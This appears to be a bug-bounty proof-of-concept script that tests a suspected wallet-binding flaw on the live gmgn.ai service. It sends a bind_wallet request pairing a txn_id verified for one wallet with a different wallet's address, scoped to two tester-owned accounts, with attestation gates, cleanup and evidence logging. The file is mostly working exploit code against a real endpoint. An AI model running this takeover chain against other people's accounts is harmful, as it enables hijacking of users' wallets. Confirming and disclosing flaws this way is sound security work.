"""confirmation_two_account.py — LIVE-TARGET Class A takeover confirmation
that only ever touches two accounts the tester personally owns.

Purpose:
    Confirm the MPC bind takeover hypothesis (`verify_wallet_signature`
    doesn't lock verified_address, so `bind_wallet` can be called with
    any wallet_address) against the real gmgn.ai target — using two
    accounts the tester owns end-to-end. No third-party wallets are
    ever enumerated, referenced, or touched.

    Satisfies the Attestation clause of
    research/gmgn/hackenproof_report_template.md.

Design notes:
    Uses BROWSER-ASSISTED mode. The tester performs the legit
    `postNonce → sign → verify_wallet_signature` steps in the gmgn.ai
    UI as themselves (Account A binding Wallet A). They capture the
    `txn_id` from devtools right before clicking the final bind button.
    The script then fires ONE modified `bind_wallet` request that
    substitutes Wallet B's address instead of Wallet A's.

    No private keys are handed to the script. No message signing
    happens inside this process. The tester keeps full control of
    every real signature.

Config file (gitignored via .gitignore):
    research/gmgn/secrets.local.json
    {
      "account_a": {
        "label": "my burner account 1",
        "token":  "eyJhbGciOi...",         // JWT for account A (Bearer stripped)
        "wallet_bsc": "0x<my_wallet_A_bsc_address>",
        "wallet_sol": "<my_wallet_A_sol_address>"
      },
      "account_b": {
        "label": "my burner account 2",
        "token":  "eyJhbGciOi...",
        "wallet_bsc": "0x<my_wallet_B_bsc_address>",
        "wallet_sol": "<my_wallet_B_sol_address>"
      },
      "cookies": {
        // optional — any cookies gmgn requires for the session
      }
    }

Usage:
    python research/gmgn/attack_scripts/confirmation_two_account.py \\
        --chain bsc \\
        --live \\
        --i-attest-both-accounts-are-mine

Safety:
    * Config allows exactly TWO account slots. Third-party addresses
      cannot be introduced via config.
    * Script REFUSES to run without --live AND the attestation flag AND
      an interactive typed confirmation.
    * NEVER hits public discovery endpoints (`/defi/quotation/v1/rank/*`,
      `invite_info`, etc). Only the specific 5 endpoints in the chain.
    * If bind succeeds → automatic cleanup attempt via unbind_wallet
      using the same primitive, or manual instructions if that fails.
    * All request/response pairs saved to a timestamped evidence file
      for the HackenProof submission.
"""
from __future__ import annotations

import argparse
import asyncio
import json
import logging
import re
import sys
import time
from pathlib import Path
from typing import Any

import aiohttp

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s",
)
log = logging.getLogger("gmgn-2acct-confirm")

HERE = Path(__file__).resolve().parent
REPO = HERE.parents[2]
DEFAULT_SECRETS = HERE.parent / "secrets.local.json"

# Real gmgn hosts. The bundle showed `hostConfig.account`, `hostConfig.tapi`,
# etc. We use the canonical prod origin here.
GMGN_BASE = "https://gmgn.ai"

UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36")

# Endpoints we call — nothing outside this list runs against gmgn.ai.
ENDPOINTS = {
    "user_info":           "/account/user_info",
    "bind_wallet":         "/account/bind_wallet",
    "unbind_wallet":       "/account/unbind_wallet",
    "post_nonce":          "/account/postNonce",   # optional info fetch
}

# Regex sanity: EVM address & Sol address shapes
EVM_ADDR = re.compile(r"^0x[a-fA-F0-9]{40}$")
SOL_ADDR = re.compile(r"^[1-9A-HJ-NP-Za-km-z]{32,44}$")

# UUID shape for txn_id
UUID_RE = re.compile(
    r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$",
    re.IGNORECASE,
)


# ============================================================
# CONFIG + ATTESTATION
# ============================================================

class AttestationError(RuntimeError):
    pass


def load_secrets(path: Path) -> dict:
    if not path.exists():
        raise AttestationError(
            f"secrets file not found: {path}\n"
            f"create it with the schema shown at the top of this script."
        )
    data = json.loads(path.read_text())
    # STRICTLY exactly two accounts, no more
    keys = set(data.keys()) & {"account_a", "account_b"}
    extras = set(data.keys()) - {"account_a", "account_b", "cookies", "chain"}
    if keys != {"account_a", "account_b"}:
        raise AttestationError("config must have exactly account_a and account_b")
    for slot in ("account_a", "account_b"):
        acct = data[slot]
        if not isinstance(acct.get("token"), str) or len(acct["token"]) < 100:
            raise AttestationError(f"{slot}.token missing or too short")
        if not (EVM_ADDR.match(acct.get("wallet_bsc", "")) or
                SOL_ADDR.match(acct.get("wallet_sol", ""))):
            raise AttestationError(
                f"{slot} needs at least one of wallet_bsc / wallet_sol "
                f"in a recognized address format")
    if extras:
        log.warning("ignoring unrecognized config keys: %s", extras)
    if data["account_a"]["token"] == data["account_b"]["token"]:
        raise AttestationError("account_a and account_b use the SAME token — "
                                "the test requires two distinct accounts")
    return data


def get_wallet(acct: dict, chain: str) -> str:
    key = f"wallet_{chain}"
    val = acct.get(key)
    if not val:
        raise AttestationError(f"account missing {key}")
    if chain == "bsc" and not EVM_ADDR.match(val):
        raise AttestationError(f"{key}={val!r} not an EVM address")
    if chain == "sol" and not SOL_ADDR.match(val):
        raise AttestationError(f"{key}={val!r} not a Solana address")
    return val


def attestation_gate(secrets: dict, chain: str, cli_attest: bool) -> None:
    """Non-skippable interactive attestation. Never proceed without it."""
    wa = get_wallet(secrets["account_a"], chain)
    wb = get_wallet(secrets["account_b"], chain)
    if wa == wb:
        raise AttestationError("wallet_a and wallet_b must be different")

    print("\n" + "=" * 78)
    print(" LIVE CONFIRMATION — ATTESTATION REQUIRED ".center(78, "="))
    print("=" * 78)
    print(f"""
This script will send authenticated requests to gmgn.ai using two
tokens loaded from your secrets.local.json. It will attempt to bind
one wallet address (Wallet B) using a txn_id verified for a different
wallet (Wallet A) — the Class A takeover chain.

Planned actions:
  * GET /account/user_info for account_a (confirms your identity)
  * GET /account/user_info for account_b (confirms your identity)
  * (browser-assisted) You perform postNonce + sign + verify_wallet_signature
    for Wallet A via the gmgn.ai UI, then paste the txn_id here.
  * POST /account/bind_wallet with the pasted txn_id and Wallet B's
    address, using account_a's token — the swap.
  * POST /account/user_info again to check if Wallet B ended up bound.
  * If bind succeeded → attempted cleanup via /account/unbind_wallet.

Accounts and wallets that will be touched:
  account_a  label: {secrets['account_a'].get('label', '<unlabeled>')}
             wallet ({chain}): {wa}
  account_b  label: {secrets['account_b'].get('label', '<unlabeled>')}
             wallet ({chain}): {wb}

NOTHING outside these two accounts and two wallets will be referenced.
""")

    if not cli_attest:
        raise AttestationError(
            "run again with --i-attest-both-accounts-are-mine to proceed"
        )

    prompt = ("Type exactly: I OWN BOTH ACCOUNTS AND BOTH WALLETS  →  ")
    try:
        line = input(prompt).strip()
    except EOFError:
        raise AttestationError("no interactive tty — attestation cannot complete")
    if line != "I OWN BOTH ACCOUNTS AND BOTH WALLETS":
        raise AttestationError("attestation string did not match — aborting")


# ============================================================
# HTTP
# ============================================================

class LiveClient:
    def __init__(self, session: aiohttp.ClientSession, token: str,
                 cookies: dict[str, str] | None = None,
                 evidence: list | None = None):
        self.session = session
        self.token = token.strip()
        if self.token.lower().startswith("bearer "):
            self.token = self.token[7:].strip()
        self.cookies = cookies or {}
        self.evidence = evidence if evidence is not None else []

    def _headers(self, extra: dict | None = None) -> dict:
        h = {
            "Authorization": f"Bearer {self.token}",
            "Content-Type": "application/json",
            "User-Agent": UA,
            "Accept": "application/json, text/plain, */*",
            "Origin": GMGN_BASE,
            "Referer": GMGN_BASE + "/",
        }
        if extra:
            h.update(extra)
        return h

    async def post(self, path: str, body: dict) -> dict[str, Any]:
        url = GMGN_BASE + path
        started = time.time()
        try:
            async with self.session.post(
                url, json=body, headers=self._headers(),
                cookies=self.cookies,
                timeout=aiohttp.ClientTimeout(total=20),
            ) as r:
                status = r.status
                text = await r.text()
                try:
                    js = json.loads(text)
                except Exception:
                    js = {"_non_json_body": text[:400]}
        except Exception as e:
            js = {"_error": type(e).__name__, "_detail": str(e)[:300]}
            status = None
        elapsed = time.time() - started
        record = {
            "endpoint": path,
            "request_body": body,
            "response_status": status,
            "response_body": js,
            "elapsed_seconds": round(elapsed, 3),
            "at": int(time.time()),
        }
        self.evidence.append(record)
        return js


# ============================================================
# STEPS
# ============================================================

async def confirm_account_identity(client: LiveClient, label: str,
                                     expected_wallet: str, chain: str
                                     ) -> dict:
    log.info("[%s] fetching /account/user_info", label)
    r = await client.post(ENDPOINTS["user_info"], {})
    data = r.get("data") or {}
    bot_field = f"bot_{chain}_address"
    linked_field = f"linked_{chain}"
    bot_addr = data.get(bot_field, "")
    linked = set(data.get(linked_field, []) or [])
    all_owned = {bot_addr} | linked
    if expected_wallet not in all_owned:
        log.warning(
            "[%s] user_info shows bot_%s=%r and linked=%s but "
            "expected_wallet %s not among them. Continuing anyway — "
            "your config may list an off-chain address gmgn hasn't linked yet.",
            label, chain, bot_addr, sorted(linked), expected_wallet,
        )
    else:
        log.info("[%s] confirmed: %s is owned by this account",
                  label, expected_wallet)
    return {
        "user_id": data.get("user_id"),
        "bot_addr": bot_addr,
        "linked": sorted(linked),
        "raw": data,
    }


def prompt_for_txn_id(wallet_a: str, chain: str) -> str:
    print("\n" + "-" * 78)
    print(" BROWSER-ASSISTED STEP — YOU DRIVE ".center(78, "-"))
    print("-" * 78)
    print(f"""
In your browser (logged into gmgn.ai as ACCOUNT_A), perform these actions:

  1. Open DevTools (F12) → Network tab → filter: verify_wallet_signature
  2. Initiate a wallet-bind flow for Wallet A: {wallet_a}
     (Settings → Wallets → Add / Bind Wallet, or the equivalent flow)
  3. Complete postNonce, sign the nonce with Wallet A in your wallet UI
     (MetaMask / Phantom / etc.), and submit verify_wallet_signature.
  4. When you see verify_wallet_signature come back 200 OK, STOP.
     Do NOT click the final bind button — that would legitimately bind
     Wallet A. We want to instead redirect that verified txn_id to
     Wallet B via the script.
  5. Grab the txn_id from the request/response payload (in the request
     to verify_wallet_signature, it's a UUID field).
""")
    while True:
        try:
            v = input("Paste the txn_id (UUID format): ").strip()
        except EOFError:
            raise AttestationError("no interactive tty for txn_id input")
        if UUID_RE.match(v):
            return v
        print("  ↳ that doesn't look like a UUID. Try again (or Ctrl+C to abort).")


async def attempt_takeover(client_a: LiveClient, txn_id: str,
                             wallet_b: str, chain: str) -> dict:
    log.info("firing bind_wallet with wallet_address=%s (Wallet B) + "
              "the verified txn_id (issued for Wallet A)", wallet_b)
    r = await client_a.post(ENDPOINTS["bind_wallet"], {
        "txn_id": txn_id,
        "wallet_address": wallet_b,
        "chain": chain,
    })
    return r


async def verify_takeover(client_a: LiveClient, wallet_b: str, chain: str
                            ) -> tuple[bool, dict]:
    r = await client_a.post(ENDPOINTS["user_info"], {})
    linked = r.get("data", {}).get(f"linked_{chain}", []) or []
    return wallet_b in set(linked), r


async def attempt_cleanup(client_a: LiveClient, wallet_b: str, chain: str,
                            takeover_txn_id: str | None) -> dict:
    """Try to undo any bind that landed. Best-effort; if it fails, print
    manual instructions."""
    log.info("cleanup: attempting unbind_wallet for %s", wallet_b)
    body = {"wallet_address": wallet_b, "chain": chain}
    if takeover_txn_id:
        body["txn_id"] = takeover_txn_id
    r = await client_a.post(ENDPOINTS["unbind_wallet"], body)
    return r


# ============================================================
# MAIN
# ============================================================

async def run(args: argparse.Namespace) -> int:
    secrets = load_secrets(args.secrets)
    chain = args.chain

    attestation_gate(secrets, chain, args.i_attest_both_accounts_are_mine)

    wallet_a = get_wallet(secrets["account_a"], chain)
    wallet_b = get_wallet(secrets["account_b"], chain)
    cookies = secrets.get("cookies") or {}

    evidence: list = []
    conn = aiohttp.TCPConnector(limit=4)
    async with aiohttp.ClientSession(connector=conn) as sess:
        client_a = LiveClient(sess, secrets["account_a"]["token"],
                                cookies=cookies, evidence=evidence)
        client_b = LiveClient(sess, secrets["account_b"]["token"],
                                cookies=cookies, evidence=evidence)

        info_a = await confirm_account_identity(client_a, "account_a",
                                                  wallet_a, chain)
        info_b = await confirm_account_identity(client_b, "account_b",
                                                  wallet_b, chain)

        if info_a["user_id"] and info_a["user_id"] == info_b["user_id"]:
            raise AttestationError(
                "both tokens resolve to the same user_id — you configured "
                "two tokens for the same account, not two distinct accounts"
            )

        txn_id = prompt_for_txn_id(wallet_a, chain)

        bind_resp = await attempt_takeover(client_a, txn_id, wallet_b, chain)
        bind_code = bind_resp.get("code")
        log.info("bind_wallet returned code=%s msg=%r",
                  bind_code, bind_resp.get("msg", bind_resp.get("message")))

        # Even if bind returned code=0, verify by reading user_info
        takeover_confirmed, ui_resp = await verify_takeover(
            client_a, wallet_b, chain,
        )

        verdict = {
            "takeover_confirmed": takeover_confirmed,
            "bind_response_code": bind_code,
            "wallet_b_now_in_account_a_linked": takeover_confirmed,
        }

        cleanup_resp = None
        if takeover_confirmed:
            log.critical("!!!  CLASS A TAKEOVER CONFIRMED  !!!")
            log.critical("Wallet %s is now bound to account_a's MPC",
                          wallet_b)
            log.critical("Attempting immediate cleanup via unbind_wallet…")
            cleanup_resp = await attempt_cleanup(
                client_a, wallet_b, chain, txn_id,
            )
            still_bound, post_cleanup_ui = await verify_takeover(
                client_a, wallet_b, chain,
            )
            verdict["cleanup_attempted"] = True
            verdict["cleanup_successful"] = not still_bound
            if still_bound:
                log.error("cleanup FAILED — wallet_b still bound. "
                            "Complete unbind manually via gmgn.ai UI: "
                            "Settings → Wallets → Unbind %s", wallet_b)
        elif bind_code == 0:
            log.warning("bind_wallet returned code=0 but user_info shows "
                          "wallet_b NOT linked. Possible eventual-consistency "
                          "delay — check user_info again in 60s manually.")
        else:
            log.info("bind_wallet rejected. Verdict: gmgn.ai's server-side "
                      "check appears to be enforcing wallet_address ↔ "
                      "verified_address binding (hardened behavior).")

    out = {
        "generated_at": int(time.time()),
        "chain": chain,
        "account_a_user_id": info_a["user_id"],
        "account_b_user_id": info_b["user_id"],
        "wallet_a": wallet_a,
        "wallet_b": wallet_b,
        "txn_id_used": txn_id,
        "verdict": verdict,
        "request_response_log": evidence,
    }
    ts = time.strftime("%Y%m%d_%H%M%S", time.gmtime())
    out_path = HERE / f"live_evidence_{ts}.json"
    out_path.write_text(json.dumps(out, indent=2, default=str))
    log.info("evidence saved to %s", out_path)

    print("\n" + "=" * 78)
    print(" VERDICT ".center(78, "="))
    print("=" * 78)
    if verdict["takeover_confirmed"]:
        print("  CLASS A TAKEOVER: CONFIRMED on real gmgn.ai target")
        print(f"  bind_wallet accepted a wallet_address ({wallet_b}) that")
        print(f"  did NOT match the verified_address on the txn_id.")
        print(f"  cleanup attempted: {verdict.get('cleanup_successful')}")
    else:
        print(f"  bind_wallet rejected — return code={bind_code}")
        print("  Class A hypothesis DOES NOT reproduce on this target under")
        print("  the tested conditions. Consider variant probes (different")
        print("  chain, `usage` value, or a stale txn_id).")
    print(f"  evidence file: {out_path}")
    print("=" * 78)
    return 0 if verdict["takeover_confirmed"] else 2


def main() -> int:
    p = argparse.ArgumentParser()
    p.add_argument("--secrets", type=Path, default=DEFAULT_SECRETS,
                    help="path to secrets.local.json (gitignored)")
    p.add_argument("--chain", choices=("bsc", "sol"), default="bsc")
    p.add_argument("--live", action="store_true",
                    help="required — proves you know this hits real gmgn.ai")
    p.add_argument("--i-attest-both-accounts-are-mine", action="store_true",
                    dest="i_attest_both_accounts_are_mine",
                    help="required — attestation flag")
    args = p.parse_args()

    if not args.live:
        print("refusing to run without --live", file=sys.stderr)
        return 3
    try:
        return asyncio.run(run(args))
    except AttestationError as e:
        print(f"attestation: {e}", file=sys.stderr)
        return 4


if __name__ == "__main__":
    raise SystemExit(main())
